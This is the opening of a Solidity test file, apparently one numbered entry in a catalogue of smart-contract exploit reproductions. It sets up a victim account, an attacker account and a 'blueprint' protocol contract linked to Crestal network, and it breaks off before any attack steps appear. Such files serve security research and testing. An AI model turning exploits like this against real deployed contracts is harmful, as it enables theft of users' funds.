// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L08_r1 is ExhibitHarness {
    uint256 private constant ALICE_PK = 0xA11CE;
    uint256 private constant UPDATE_COST = 1 ether;
    bytes32 private constant PROJECT_ID = keccak256("L08_PROJECT_ID");
    string private constant SERVER_URL = "app.crestal.network";

    function exploit() internal override {
        address alice = vm.addr(ALICE_PK);
        address bob = address(0xB0B);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
       